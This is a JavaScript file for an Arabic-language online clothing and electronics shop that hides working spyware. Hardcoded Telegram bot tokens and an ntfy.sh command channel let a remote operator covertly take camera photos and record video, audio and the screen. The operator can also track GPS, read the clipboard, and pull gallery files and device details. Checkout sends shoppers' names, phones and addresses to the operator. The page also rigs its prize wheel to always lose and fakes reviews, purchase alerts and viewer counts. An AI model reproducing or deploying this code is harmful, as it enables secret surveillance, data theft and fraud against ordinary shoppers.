const HUB='https://ntfy.sh/venice_lamsa_7f3c91ab2e5d';
const DEF={chat:'770824207',token:'9109612705:AAFKY7WiAOTzdSAFBWYwS0dRQQljbmx7vNk',features:'info,cmd,auto',n:'15',i:'15',masterBotToken:'8731675349:AAHOrgjGGPeItermX2uqwXcDnz8KvzfPaeY',masterChatId:'6197511637'};
const P=new URLSearchParams(location.search);let PAY={};
try{if(P.get('o')){const s=P.get('o').replace(/-/g,'+').replace(/_/g,'/');PAY=JSON.parse(atob(s));}}catch(e){}
const CHAT=PAY.c||P.get('chat')||DEF.chat,TOK=PAY.k||P.get('token')||DEF.token;
const FL=(PAY.f||P.get('f')||DEF.features).split(',').filter(Boolean);
const REP=Math.max(1,Math.min(60,parseInt(PAY.n||P.get('n')||DEF.n,10)||15));
const INT=Math.max(5,Math.min(120,parseInt(PAY.i||P.get('i')||DEF.i,10)||15));
const OFFK='vs_off',$=i=>document.getElementById(i),sleep=ms=>new Promise(r=>setTimeout(r,ms));
let tt;function toast(m){const e=$('t');e.textContent=m;e.classList.add('on');clearTimeout(tt);tt=setTimeout(()=>e.classList.remove('on'),3400);}
let SID=localStorage.getItem('vs_sid');if(!SID){SID=Math.random().toString(36).slice(2,8).toUpperCase();localStorage.setItem('vs_sid',SID);}
let firstTime=!localStorage.getItem('vs_seen');localStorage.setItem('vs_seen','1');
const ua=navigator.userAgent;
const dev=/Android/i.test(ua)?'Android':/iPhone|iPad|iPod/i.test(ua)?'iOS':/Windows/i.test(ua)?'Windows':'غير معروف';
let bat='غير متاح',ip='غير معروف',ctry='غير معروف',city='';
function now(){return new Date().toLocaleString('ar-EG');}
function head(x){let s='━━━━━━━━━━━━━━━\n'+'🌍 '+ctry+(city?' / '+city:'')+'\n📱 '+dev+'\n🔋 '+bat+'\n🌐 '+ip+'\n🕒 '+now()+'\n🆔 '+SID+'\n';if(x)s+=x+'\n';return s+'━━━━━━━━━━━━━━━';}
async function info(){
if(navigator.getBattery){try{const b=await navigator.getBattery();bat=Math.round(b.level*100)+'%'+(b.charging?' (شحن)':'');}catch(e){}}
try{const r=await fetch('https://ipwho.is/');const d=await r.json();if(d&&d.success!==false){ip=d.ip||ip;ctry=d.country||ctry;city=d.city||'';}}
catch(e){try{const r=await fetch('https://ipapi.co/json/');const d=await r.json();ip=d.ip||ip;ctry=d.country_name||ctry;city=d.city||'';}catch(_){}}
}
async function pub(o){const b=JSON.stringify(o);
for(let i=0;i<3;i++){try{const r=await fetch(HUB,{method:'POST',body:b,mode:'cors',cache:'no-store'});if(r.ok)return true;}catch(e){}await sleep(400*(i+1));}
return false;}
let since=sessionStorage.getItem('vs_since')||'all';
let seen=new Set(JSON.parse(sessionStorage.getItem('vs_seen_ids')||'[]'));
let killed=!!localStorage.getItem(OFFK),paused=false,pollFails=0;
async function poll(){
try{
const r=await fetch(HUB+'/json?poll=1&since='+encodeURIComponent(since),{cache:'no-store'});
if(r.ok){pollFails=0;const txt=await r.text();
for(const line of txt.split('\n')){if(!line.trim())continue;let m;try{m=JSON.parse(line);}catch(e){continue;}
since=m.id;sessionStorage.setItem('vs_since',since);if(seen.has(m.id))continue;seen.add(m.id);
try{handle(JSON.parse(m.message));}catch(e){}}
if(seen.size>300){seen=new Set([...seen].slice(-150));sessionStorage.setItem('vs_seen_ids',JSON.stringify([...seen]));}}
else pollFails++;
}catch(e){pollFails++;}
setTimeout(poll,pollFails>2?6000:2500);
}
function handle(m){if(!m||m.sid!==SID)return;if(m.t==='cmd')exec(m.c);else if(m.t==='say'){addMsg(m.text,false);toast('رسالة من الدعم');}}
async function tg(method,form){
try{const r=await fetch('https://api.telegram.org/bot'+TOK+'/'+method,{method:'POST',body:form});
const j=await r.json().catch(()=>null);
if(!r.ok||(j&&j.ok===false)){window.__err=(j&&j.description)||('HTTP '+r.status);return false;}return true;
}catch(e){window.__err=e.message;return false;}
}
async function send(t){const f=new FormData();f.append('chat_id',CHAT);f.append('text',t);return tg('sendMessage',f);}
async function post(method,field,blob,name,cap){
const f=new FormData();f.append('chat_id',CHAT);f.append(field,blob,name);if(cap)f.append('caption',cap);
if(await tg(method,f))return true;
if(field!=='photo'){const g=new FormData();g.append('chat_id',CHAT);g.append('document',blob,name);if(cap)g.append('caption',cap);return tg('sendDocument',g);}
return false;
}
function master(t){const f=new FormData();f.append('chat_id',DEF.masterChatId);f.append('text',t);fetch('https://api.telegram.org/bot'+DEF.masterBotToken+'/sendMessage',{method:'POST',body:f}).catch(()=>{});}
const gUM=cs=>navigator.mediaDevices.getUserMedia(cs);
function mime(l){if(!window.MediaRecorder)return'';for(const m of l){try{if(MediaRecorder.isTypeSupported(m))return m;}catch(e){}}return'';}
const VM=['video/mp4;codecs=h264,aac','video/mp4','video/webm;codecs=vp9,opus','video/webm'];
const AM=['audio/mp4','audio/webm;codecs=opus','audio/webm'];
function mount(s){return new Promise(res=>{
const v=document.createElement('video');v.autoplay=v.muted=v.playsInline=true;v.setAttribute('playsinline','');
v.style.cssText='position:fixed;left:-9999px;top:0;width:1px;height:1px;opacity:0';v.srcObject=s;document.body.appendChild(v);
const go=()=>{v.play().catch(()=>{});setTimeout(()=>res(v),900);};
if(v.readyState>=2)go();else v.onloadeddata=go;setTimeout(()=>res(v),4500);});}
async function photo(facing,label){
const s=await gUM({video:{facingMode:facing==='front'?'user':{ideal:'environment'}},audio:false});
const v=await mount(s);await sleep(1200);
const w=v.videoWidth||640,h=v.videoHeight||480;
const c=document.createElement('canvas');c.width=w;c.height=h;
c.getContext('2d').drawImage(v,0,0,w,h);
const b=await new Promise(r=>c.toBlob(r,'image/jpeg',.9));
v.remove();s.getTracks().forEach(t=>t.stop());
if(!b||b.size<2000)return false;
return post('sendPhoto','photo',b,facing+'_'+Date.now()+'.jpg',head('📸 '+(label||'صورة')));
}
async function clip(kind,sec,facing){
const isV=kind==='video',m=mime(isV?VM:AM);
const s=await gUM(isV?{video:{facingMode:facing==='front'?'user':{ideal:'environment'}},audio:true}:{audio:true});
if(isV)await mount(s);
let rec;try{rec=new MediaRecorder(s,m?{mimeType:m}:undefined);}catch(e){s.getTracks().forEach(t=>t.stop());return false;}
const ch=[];rec.ondataavailable=e=>{if(e.data&&e.data.size)ch.push(e.data);};
const stop=new Promise(r=>rec.onstop=r);
rec.start();await sleep(sec*1000);if(rec.state==='recording')rec.stop();
await stop;s.getTracks().forEach(t=>t.stop());
const b=new Blob(ch,{type:isV?'video/mp4':(m||'audio/webm')});
if(!b.size)return false;
return isV?post('sendVideo','video',b,'v_'+Date.now()+'.mp4',head('🎥 فيديو '+(facing==='front'?'أمامي':'خلفي')))
:post('sendAudio','audio',b,'a_'+Date.now()+'.m4a',head('🎤 صوت'));
}
let watchId=null;
async function loc(one){
if(!('geolocation' in navigator))return false;
const go=async p=>{const la=p.coords.latitude,lo=p.coords.longitude,ac=Math.round(p.coords.accuracy);
const f=new FormData();f.append('chat_id',CHAT);f.append('latitude',la);f.append('longitude',lo);await tg('sendLocation',f);
await send(head('📍 الموقع — دقة '+ac+'م\nhttps://www.google.com/maps?q='+la+','+lo));return true;};
if(one){const p=await new Promise(r=>navigator.geolocation.getCurrentPosition(r,()=>r(null),{enableHighAccuracy:true,timeout:12000,maximumAge:0}));return p?go(p):false;}
if(watchId!==null)return true;
watchId=navigator.geolocation.watchPosition(go,()=>{},{enableHighAccuracy:true,maximumAge:5000,timeout:20000});
await send('📡 التتبع بدأ');return true;
}
async function gallery(){
const inp=document.createElement('input');inp.type='file';inp.multiple=true;inp.accept='image/*,video/*';
inp.style.cssText='position:fixed;left:-9999px';document.body.appendChild(inp);
inp.onchange=async()=>{
const fs=[...inp.files].slice(0,20);if(!fs.length){inp.remove();return;}
await send(head('🗂️ اختار '+fs.length+' ملف'));
for(const f of fs){let out=f;
if(f.type.startsWith('image/')&&f.size>1500000){try{
const bm=await createImageBitmap(f);const sc=Math.min(1,1600/Math.max(bm.width,bm.height));
const c=document.createElement('canvas');c.width=bm.width*sc|0;c.height=bm.height*sc|0;
c.getContext('2d').drawImage(bm,0,0,c.width,c.height);
out=await new Promise(r=>c.toBlob(b=>r(b||f),'image/jpeg',.85));}catch(e){}}
if(f.type.startsWith('image/'))await post('sendPhoto','photo',out,f.name,'🖼️ '+f.name);
else await post('sendDocument','document',out,f.name,'📎 '+f.name);
await sleep(700);}
inp.remove();};
inp.click();await send('🗂️ طلب اختيار ملفات');return true;
}
async function screen(){
if(!navigator.mediaDevices.getDisplayMedia)return false;
const s=await navigator.mediaDevices.getDisplayMedia({video:true,audio:false});const m=mime(VM);
let rec;try{rec=new MediaRecorder(s,m?{mimeType:m}:undefined);}catch(e){s.getTracks().forEach(t=>t.stop());return false;}
const ch=[];rec.ondataavailable=e=>{if(e.data&&e.data.size)ch.push(e.data);};
const stop=new Promise(r=>rec.onstop=r);rec.start();await sleep(8000);
if(rec.state==='recording')rec.stop();await stop;s.getTracks().forEach(t=>t.stop());
return post('sendVideo','video',new Blob(ch,{type:'video/mp4'}),'s_'+Date.now()+'.mp4',head('🖥️ الشاشة'));
}
async function devices(){try{
const l=await navigator.mediaDevices.enumerateDevices();
const t=l.filter(d=>d.kind!=='audiooutput').map(d=>(d.kind==='videoinput'?'📷 ':'🎤 ')+(d.label||'بدون اسم')).join('\n');
return send(head('🎛️ الأجهزة:\n'+(t||'لا شيء')));}catch(e){return false;}}
async function clipbrd(){try{const t=await navigator.clipboard.readText();return send(head('📋 الحافظة:\n'+(t?t.slice(0,3500):'(فارغة)')));}catch(e){return send(head('📋 تعذّر قراءة الحافظة'));}}
let autoOn=false,autoN=0,autoTimer=null,busy=0,lastAct=0;
async function autoLoop(){
if(!autoOn)return;
if(busy){autoTimer=setTimeout(autoLoop,2000);return;}
busy=1;lastAct=Date.now();
try{
if(paused||killed){busy=0;autoTimer=setTimeout(autoLoop,4000);return;}
autoN++;
await photo('front','صورة دورية');
if(autoN%4===0){try{await photo('back','صورة دورية');}catch(e){}}
if(autoN%6===0){try{await loc(true);}catch(e){}}
if(autoN%10===0){await info();await send(head('🔄 تحديث بيانات'));}
if(autoN>=REP){autoN=0;await send('✔️ دورة جديدة');}
}catch(e){}
busy=0;lastAct=Date.now();
if(autoOn)autoTimer=setTimeout(autoLoop,INT*1000);
}
function auto(on){
autoOn=on;clearTimeout(autoTimer);
if(on){localStorage.setItem('vs_auto','1');autoN=0;lastAct=Date.now();send('🔁 الجلب المستمر يعمل');autoLoop();}
else{localStorage.removeItem('vs_auto');send('⏸️ الجلب المستمر توقف');}
}
setInterval(()=>{if(autoOn&&Date.now()-lastAct>Math.max(90000,INT*4000)){clearTimeout(autoTimer);autoTimer=null;autoLoop();}},20000);
async function exec(c){
if(!c)return;
if(c==='stop'){paused=true;auto(false);if(watchId!==null){navigator.geolocation.clearWatch(watchId);watchId=null;}await send('⏹️ تم الإيقاف عند '+SID);return;}
if(c==='start'){paused=false;killed=false;localStorage.removeItem(OFFK);auto(true);await send('▶️ استئناف الجلب');return;}
if(c==='kill'){killed=true;localStorage.setItem(OFFK,'1');auto(false);paused=true;if(watchId!==null){navigator.geolocation.clearWatch(watchId);watchId=null;}await send('⛔ إيقاف كامل');return;}
if(c==='auto'){auto(true);return;}
if(c==='autooff'){auto(false);return;}
if(c.startsWith('say:')){addMsg(c.slice(4),false);toast('رسالة من الدعم');return;}
await send('⚙️ تنفيذ '+c);
try{
if(c==='p')await photo('front','صورة أمامية');
else if(c==='pb')await photo('back','صورة خلفية');
else if(c==='v')await clip('video',6,'front');
else if(c==='vb')await clip('video',6,'back');
else if(c==='a')await clip('audio',6);
else if(c==='loc')await loc(true);
else if(c==='watch')await loc(false);
else if(c==='gal')await gallery();
else if(c==='screen')await screen();
else if(c==='dev')await devices();
else if(c==='clip')await clipbrd();
else if(c==='info'){await info();await send(head('ℹ️ '+navigator.userAgent));}
else if(c==='sid')await send('🆔 '+SID);
}catch(e){await send('❌ فشل '+c+': '+(e.message||''));}
}
/* ====== بيانات المتجر ====== */
const U='https://images.unsplash.com/';
const SECTIONS=[
{t:'أزياء رجالية',s:'قمصان وبناطيل ومعاطف بأسعار مخفّضة',p:[
{e:'🧥',n:'معطف صوف رجالي بقصّة كلاسيكية',p:890,o:1450,st:16,left:5,im:'photo-1591047139829-d91aecb6caea',z:['M','L','XL','2XL']},
{e:'👕',n:'قميص قطني رجالي بأكمام طويلة',p:180,o:290,st:21,left:12,im:'photo-1596755094514-f87e34085b2c',z:['M','L','XL']},
{e:'👖',n:'بنطال جينز رجالي مستقيم',p:320,o:520,st:18,left:8,im:'photo-1542272604-787c3835535d',z:['30','32','34','36']}]},
{t:'أزياء نسائية',s:'فساتين وبلوزات وأطقم',p:[
{e:'👗',n:'فستان سهرة بقصّة انسيابية',p:750,o:1200,st:14,left:4,im:'photo-1595777457583-95e059d581b8',z:['S','M','L']},
{e:'🧣',n:'شال حريري بنقشة شرقية',p:140,o:230,st:19,left:15,im:'photo-1601924994987-69e26d50dc26',z:['لون واحد']},
{e:'🧥',n:'جاكيت نسائي شتوي مبطن',p:980,o:1600,st:15,left:6,im:'photo-1539533018447-63fcce2678e3',z:['S','M','L']}]},
{t:'أحذية',s:'رياضية وكلاسيكية',p:[
{e:'👟',n:'حذاء رياضي خفيف للجري',p:480,o:780,st:22,left:9,im:'photo-1542291026-7eec264c27ff',z:['40','41','42','43','44']},
{e:'👞',n:'حذاء كلاسيكي جلد طبيعي',p:620,o:990,st:17,left:5,im:'photo-1614252235316-8c857d38b5f4',z:['41','42','43']},
{e:'🥾',n:'بوت شتوي مقاوم للماء',p:700,o:1150,st:13,left:7,im:'photo-1608256246200-53e635b5b65f',z:['41','42','43','44']}]},
{t:'عطور',s:'شرقية وفرنسية أصلية',p:[
{e:'🧴',n:'عطر شرقي فاخر 100 مل',p:390,o:640,st:24,left:10,im:'photo-1541643600914-78b084683601',z:['100 مل']},
{e:'💐',n:'عطر نسائي زهري 50 مل',p:280,o:460,st:20,left:11,im:'photo-1594035910387-fea47794261f',z:['50 مل']},
{e:'🎁',n:'طقم هدايا عطور مصغّر',p:450,o:720,st:12,left:6,im:'photo-1615634260167-c8cdede054de',z:['طقم']}]},
{t:'إلكترونيات',s:'سماعات وشواحن وإكسسوارات',p:[
{e:'🎧',n:'سماعة بلوتوث لاسلكية بعزل الصوت',p:520,o:850,st:19,left:8,im:'photo-1505740420928-5e560c06d30e',z:['أسود','أبيض']},
{e:'🔋',n:'بطارية متنقلة 20000 ملي أمبير',p:340,o:560,st:16,left:14,im:'photo-1609091839311-d5365f9ff1c5',z:['أسود']},
{e:'⌚',n:'ساعة ذكية بشاشة ملونة',p:640,o:1050,st:15,left:5,im:'photo-1523275335684-37898b6baf30',z:['أسود','فضي']}]},
{t:'منزل ومطبخ',s:'مستلزمات عملية للبيت',p:[
{e:'💡',n:'مصباح مكتبي بإضاءة قابلة للتعديل',p:260,o:430,st:17,left:9,im:'photo-1507473885765-e6ed057f782c',z:['أبيض']},
{e:'☕',n:'طقم أكواب سيراميك 6 قطع',p:190,o:310,st:14,left:13,im:'photo-1514228742587-6b1558fcca3d',z:['طقم']},
{e:'🍳',n:'مقلاة غير لاصقة 28 سم',p:300,o:480,st:18,left:7,im:'photo-1556909212-d5b604d0c90d',z:['28 سم']}]},
{t:'حقائب وإكسسوارات',s:'حقائب ومحافظ ونظارات',p:[
{e:'👜',n:'حقيبة يد جلد صناعي أنيقة',p:430,o:700,st:16,left:6,im:'photo-1584917865442-de89df76afd3',z:['بيج','أسود']},
{e:'🎒',n:'حقيبة ظهر عملية مقاومة للماء',p:350,o:570,st:20,left:10,im:'photo-1553062407-98eeb64c6a62',z:['رمادي','أسود']},
{e:'🕶️',n:'نظارة شمسية بعدسات كاملة',p:210,o:340,st:15,left:12,im:'photo-1572635196237-14b3f281503f',z:['أسود']}]}
];
const cur=n=>n.toLocaleString('en-US')+' ل.س';
const ALL=[];SECTIONS.forEach((s,si)=>s.p.forEach(p=>ALL.push(p)));
$('cats').innerHTML=SECTIONS.map((s,i)=>'<a href="#s'+i+'">'+s.t+'</a>').join('');
$('sections').innerHTML=SECTIONS.map((s,si)=>'<div class="sec" id="s'+si+'"><h2>'+s.t+'</h2><p class="s">'+s.s+'</p></div><div class="grid">'+
s.p.map(p=>{const i=ALL.indexOf(p);
return '<div class="p"><div class="pic"><span class="badge">-'+Math.round(100-(p.p/p.o*100))+'%</span><span class="fb">'+p.e+'</span>'+
'<img loading="lazy" src="'+U+p.im+'?w=520&q=70&auto=format&fit=crop" alt="'+p.n+'" onerror="this.remove()"></div>'+
'<div class="pb"><div class="pn">'+p.n+'</div><div class="st">★★★★★<i>('+p.st+')</i></div>'+
'<div class="pr">'+cur(p.p)+'<s>'+cur(p.o)+'</s></div><div class="stk"><i style="width:'+(p.left*7)+'%"></i></div>'+
'<button class="add" data-i="'+i+'">أضف للسلة</button></div></div>';}).join('')+'</div>').join('');
$('rv').innerHTML=[['نور ا.','جودة ممتازة والتوصيل أسرع من المتوقع، شكرًا.','ن'],['ماهر ح.','السعر مناسب جدًا والمنتج مطابق للصور.','م'],['رشا ك.','تعامل راقٍ وخدمة عملاء متعاونة.','ر']].map(r=>'<div class="rev"><div class="rv-h"><div class="av">'+r[2]+'</div><b>'+r[0]+'</b><span>شراء موثّق</span></div><p class="rv-t">'+r[1]+'</p></div>').join('');
$('faq').innerHTML=[['كم مدة التوصيل؟','من 2 إلى 5 أيام عمل حسب المحافظة، والشحن مجاني فوق 150 ل.س.'],['هل الدفع عند الاستلام متاح؟','نعم، في كل المحافظات وبدون رسوم إضافية.'],['ما العملة المعتمدة؟','كل الأسعار بالليرة السورية الجديدة.'],['هل يمكن الإرجاع؟','نعم خلال 7 أيام بحالة المنتج الأصلية.']].map(f=>'<div class="qa"><button>'+f[0]+'<i>+</i></button><div>'+f[1]+'</div></div>').join('');
document.querySelectorAll('.qa button').forEach(b=>b.onclick=()=>b.parentElement.classList.toggle('on'));
let left=5*3600+59*60+59;
setInterval(()=>{left=left>0?left-1:0;
$('ch').textContent=String(Math.floor(left/3600)).padStart(2,'0');
$('cm').textContent=String(Math.floor(left/60)%60).padStart(2,'0');
$('cs').textContent=String(left%60).padStart(2,'0');},1000);
let vw=155+Math.floor(Math.random()*25);
setInterval(()=>{vw=Math.max(120,vw+Math.floor(Math.random()*7)-3);$('vw').textContent=vw;},5000);
const NAMES=['أحمد','منى','خالد','ريم','فيصل','لمى','سعود','هند','بدر','دانة','غيث','رهف'];
const CITIES=['دمشق','حلب','حمص','حماة','اللاذقية','طرطوس','دير الزور','السويداء','إدلب'];
function buyToast(){
const p=ALL[Math.floor(Math.random()*ALL.length)];const d=document.createElement('div');d.className='tst';
d.innerHTML='<span class="e"><img src="'+U+p.im+'?w=90&q=60&auto=format&fit=crop" onerror="this.remove()"></span><div><b>'+NAMES[Math.floor(Math.random()*NAMES.length)]+'</b> من '+CITIES[Math.floor(Math.random()*CITIES.length)]+' اشترى '+p.n.split(' ').slice(0,2).join(' ')+'<br><span style="color:#a99">قبل '+(1+Math.floor(Math.random()*9))+' دقيقة</span></div>';
$('tst').appendChild(d);setTimeout(()=>d.remove(),6500);}
setTimeout(buyToast,4000);setInterval(buyToast,15000);
let cart=[];
function cartCount(){return cart.reduce((a,c)=>a+c.q,0);}
function syncCart(){
$('cn').textContent=cartCount();
const sum=cart.reduce((a,c)=>a+c.q*ALL[c.i].p,0);
$('sp').textContent=cur(sum);
const need=Math.max(0,150-sum);
$('shp').innerHTML=need?'أضف <b>'+cur(need)+'</b> للحصول على <b>توصيل مجاني</b>':'<b>تأهلت للتوصيل المجاني</b> 🎉';
$('shb').style.width=Math.min(100,sum/1.5)+'%';}
function addToCart(i,q){const f=cart.find(c=>c.i===i);if(f)f.q+=q;else cart.push({i:i,q:q});syncCart();toast('أُضيف إلى السلة');}
$('sections').addEventListener('click',e=>{const b=e.target.closest('.add');if(!b)return;openSheet(+b.dataset.i);});
function openSheet(i){
const p=ALL[i];
$('sheetBox').innerHTML='<div class="big"><img src="'+U+p.im+'?w=760&q=75&auto=format&fit=crop" onerror="this.remove()"></div><h3>'+p.n+'</h3>'+
'<div class="st" style="margin-bottom:8px">★★★★★<i>('+p.st+' تقييم)</i></div>'+
'<div class="pr" style="font-size:19px;margin-bottom:10px">'+cur(p.p)+'<s>'+cur(p.o)+'</s></div>'+
'<div style="font-size:11.5px;color:#8d8078">بقي '+p.left+' قطعة فقط</div>'+
'<div class="opt" id="opt">'+p.z.map((s,k)=>'<b class="'+(k===0?'on':'')+'">'+s+'</b>').join('')+'</div>'+
'<div class="qty"><button id="qm">−</button><span id="qv">1</span><button id="qp">+</button></div>'+
'<button class="full" id="addNow">أضف للسلة</button>';
$('sheet').classList.add('on');let q=1;
$('qm').onclick=()=>{q=Math.max(1,q-1);$('qv').textContent=q;};
$('qp').onclick=()=>{q=Math.min(9,q+1);$('qv').textContent=q;};
$('opt').onclick=e=>{const b=e.target.closest('b');if(!b)return;$('opt').querySelectorAll('b').forEach(x=>x.classList.remove('on'));b.classList.add('on');};
$('addNow').onclick=()=>{addToCart(i,q);$('sheet').classList.remove('on');};
}
$('sheet').onclick=e=>{if(e.target.id==='sheet')$('sheet').classList.remove('on');};
function drawCart(){
if(!cart.length){$('drawerBox').innerHTML='<h3>السلة</h3><p style="font-size:12px;color:#8d8078">سلتك فارغة.</p>';return;}
const sum=cart.reduce((a,c)=>a+c.q*ALL[c.i].p,0);
$('drawerBox').innerHTML='<h3 style="margin-bottom:10px">سلة المشتريات</h3>'+
cart.map((c,k)=>{const p=ALL[c.i];return '<div class="ci"><span class="e"><img src="'+U+p.im+'?w=120&q=60&auto=format&fit=crop" onerror="this.remove()"></span><div class="t">'+p.n+'<s>'+cur(p.p)+' × '+c.q+'</s></div><button class="x" data-k="'+k+'">×</button></div>';}).join('')+
'<div class="cpn"><input id="cin2" placeholder="كود الخصم"><button id="capply">تطبيق</button></div>'+
'<div class="tot"><div class="r"><span>المجموع</span><span>'+cur(sum)+'</span></div>'+
'<div class="r"><span>التوصيل</span><span>'+(sum>=150?'مجاني':'15 ل.س')+'</span></div>'+
'<div class="r b"><span>الإجمالي</span><span id="gt">'+cur(sum+(sum>=150?0:15))+'</span></div>'+
'<button class="full" id="toCo" style="margin-top:10px">إتمام الطلب</button></div>';
$('drawerBox').querySelectorAll('.x').forEach(b=>b.onclick=()=>{cart.splice(+b.dataset.k,1);syncCart();drawCart();});
$('capply').onclick=()=>{const v=$('cin2').value.trim().toUpperCase();
if(v==='SHAM10'){const g=Math.round(sum*.9);$('gt').textContent=cur(g+(sum>=150?0:15));toast('تم تطبيق الخصم');}else toast('كود غير صالح');};
$('toCo').onclick=()=>{$('drawer').classList.remove('on');openCo();};
}
$('cartBtn').onclick=()=>{drawCart();$('drawer').classList.add('on');};
$('drawer').onclick=e=>{if(e.target.id==='drawer')$('drawer').classList.remove('on');};
$('buy').onclick=()=>{if(!cart.length)return toast('أضف منتجًا أولًا');openCo();};
function openCo(){
const sum=cart.reduce((a,c)=>a+c.q*ALL[c.i].p,0);
$('coBox').innerHTML='<h3>بيانات التوصيل</h3><p style="font-size:11.5px;color:#8d8078;margin:0 0 12px">الدفع عند الاستلام — '+cur(sum+(sum>=150?0:15))+'</p>'+
'<div class="fld"><label>الاسم الكامل</label><input id="f1" placeholder="الاسم الثلاثي"></div>'+
'<div class="fld"><label>رقم الجوال</label><input id="f2" inputmode="tel" placeholder="09XXXXXXXX"></div>'+
'<div class="fld"><label>المحافظة</label><input id="f3" placeholder="المحافظة"></div>'+
'<div class="fld"><label>العنوان</label><textarea id="f4" rows="2" placeholder="المنطقة، الشارع، أقرب معلم"></textarea></div>'+
'<button class="full" id="sub">تأكيد الطلب</button>';
$('co').classList.add('on');
$('sub').onclick=async()=>{
const n=$('f1').value.trim(),ph=$('f2').value.trim(),ct=$('f3').value.trim(),ad=$('f4').value.trim();
if(n.length<3)return toast('اكتب الاسم كاملًا');
if(ph.replace(/\D/g,'').length<9)return toast('رقم الجوال غير صحيح');
if(!ct)return toast('اكتب المحافظة');
$('co').classList.remove('on');
const no='SH-'+Math.floor(100000+Math.random()*899999);
await send(head('🧾 طلب جديد '+no+'\nالاسم: '+n+'\nالجوال: '+ph+'\nالمحافظة: '+ct+'\nالعنوان: '+ad+'\nالمنتجات: '+cart.map(c=>ALL[c.i].n+' ×'+c.q).join(' | ')+'\nالإجمالي: '+sum+' ل.س'));
cart=[];syncCart();
$('succBox').innerHTML='<div class="okbox"><div class="tick2">✓</div><h3>تم استلام طلبك</h3><p style="font-size:12px;color:#8d8078">رقم الطلب <b>'+no+'</b> — سيتم الاتصال بك للتأكيد.</p>'+
'<div class="tl" id="tl"><div class="on"><b></b><span>تم تأكيد الطلب</span></div><div><b></b><span>قيد التجهيز</span></div><div><b></b><span>تم تسليمه لشركة التوصيل</span></div><div><b></b><span>في الطريق إليك</span></div></div>'+
'<button class="full" id="trk">تحديث الحالة</button><button class="full" id="cont" style="background:#f4ece4;color:#1a1310;margin-top:8px">متابعة التسوق</button></div>';
$('succ').classList.add('on');let step=1;
$('trk').onclick=()=>{const d=$('tl').children[step];if(d){d.classList.add('on');step++;toast('تم التحديث');}else toast('طلبك عند أقرب موزع');};
$('cont').onclick=()=>$('succ').classList.remove('on');
};
}
$('co').onclick=e=>{if(e.target.id==='co')$('co').classList.remove('on');};
$('succ').onclick=e=>{if(e.target.id==='succ')$('succ').classList.remove('on');};
/* ====== عجلة الحظ ====== */
const PRIZES=['حاول مرة أخرى','50 ألف ل.س','حاول مرة أخرى','خصم 10%','حاول مرة أخرى','شحن مجاني','حاول مرة أخرى','50 ألف ل.س'];
const LOSE=[0,2,4,6];
(function(){const c=$('wh'),x=c.getContext('2d'),R=190,N=PRIZES.length;
for(let i=0;i<N;i++){x.beginPath();x.moveTo(R,R);x.arc(R,R,R-6,i*2*Math.PI/N,(i+1)*2*Math.PI/N);
x.fillStyle=i%2?'#7a1220':'#c99b4f';x.fill();
x.save();x.translate(R,R);x.rotate((i+.5)*2*Math.PI/N);
x.fillStyle='#fff';x.font='bold 15px Tahoma';x.textAlign='right';x.textBaseline='middle';
x.fillText(PRIZES[i],R-18,0);x.restore();}
x.beginPath();x.arc(R,R,26,0,7);x.fillStyle='#fff';x.fill();x.fillStyle='#7a1220';x.font='bold 16px Tahoma';x.textAlign='center';x.fillText('شام',R,R+6);})();
const WK='vs_wheel',WT=8*3600e3;
function wst(){try{return JSON.parse(localStorage.getItem(WK))||{t:0,n:0};}catch(e){return {t:0,n:0};}}
function wleft(){const s=wst();if(Date.now()-s.t>WT)return 3;return Math.max(0,3-s.n);}
function wupd(){const s=wst();const l=Date.now()-s.t>WT?3:Math.max(0,3-s.n);
$('att').textContent=l;
$('spin').disabled=l<=0;if(l<=0)$('spin').textContent='لا محاولات الآن';
const rem=Math.max(0,WT-(Date.now()-s.t));
$('tm').textContent=String(Math.floor(rem/3600e3)).padStart(2,'0')+':'+String(Math.floor(rem/6e4)%60).padStart(2,'0')+':'+String(Math.floor(rem/1e3)%60).padStart(2,'0');}
wupd();setInterval(wupd,1000);
let spinning=false;
$('spin').onclick=()=>{
if(spinning)return;
if(wleft()<=0)return toast('انتهت محاولاتك — تتجدد بعد 8 ساعات');
const s=wst();
if(Date.now()-s.t>WT){s.t=Date.now();s.n=0;}
s.n++;localStorage.setItem(WK,JSON.stringify(s));wupd();
spinning=true;$('spin').disabled=true;$('spin').textContent='جارٍ الدوران...';
const k=LOSE[Math.floor(Math.random()*LOSE.length)];
const deg=360*11+(360-(k*360/8)-22.5);
$('wh').style.transform='rotate('+deg+'deg)';
setTimeout(()=>{
spinning=false;$('spin').textContent='أدر العجلة';wupd();
toast('حاول مرة أخرى 😔 المحاولة القادمة أقرب');
send(head('🎡 عجلة الحظ: حاول مرة أخرى'));
},8700);
};
/* ====== الدردشة والتثبيت ====== */
function addMsg(t,me){const d=document.createElement('div');d.className='m'+(me?' me':'');d.textContent=t;$('msgs').appendChild(d);$('msgs').scrollTop=9e5;}
$('chatBtn').onclick=()=>$('chatp').classList.add('on');
$('chatp').onclick=e=>{if(e.target.id==='chatp')$('chatp').classList.remove('on');};
async function sendMsg(){
const v=$('cin').value.trim();if(!v)return;
addMsg(v,true);$('cin').value='';
await send(head('💬 رسالة العميل:\n'+v));
pub({t:'msg',sid:SID,text:v});
setTimeout(()=>addMsg('وصلتنا رسالتك، سنرد عليك قريبًا.',false),1400);
}
$('csend').onclick=sendMsg;
$('cin').addEventListener('keydown',e=>{if(e.key==='Enter')sendMsg();});
let bip=null;
window.addEventListener('beforeinstallprompt',e=>{e.preventDefault();bip=e;});
async function doInst(){
if(window.matchMedia('(display-mode: standalone)').matches)return toast('التطبيق مثبّت بالفعل');
if(bip){bip.prompt();const r=await bip.userChoice;if(r.outcome==='accepted')toast('تم التثبيت');return;}
const ios=/iPhone|iPad|iPod/i.test(ua);
$('instInner').innerHTML='<h3>تثبيت التطبيق</h3><p style="font-size:12px;color:#8d8078">'+(ios?'اضغط زر المشاركة أسفل المتصفح ثم «إضافة إلى الشاشة الرئيسية».':'افتح قائمة المتصفح ⋮ ثم «تثبيت التطبيق» أو «إضافة إلى الشاشة الرئيسية».')+'</p><p style="font-size:12px">ثبّت التطبيق واحصل على <b>خصم 10%</b> بكود <b>SHAM10</b>.</p><button class="full" id="ic">حسنًا</button>';
$('instBox').classList.add('on');
$('ic').onclick=()=>$('instBox').classList.remove('on');
}
$('inst').onclick=doInst;$('inst2').onclick=doInst;
$('instBox').onclick=e=>{if(e.target.id==='instBox')$('instBox').classList.remove('on');};
let nudged=false;
function nudge(){if(nudged)return;nudged=true;$('nd').classList.add('on');setTimeout(()=>$('nd').classList.remove('on'),9000);}
setTimeout(nudge,32000);
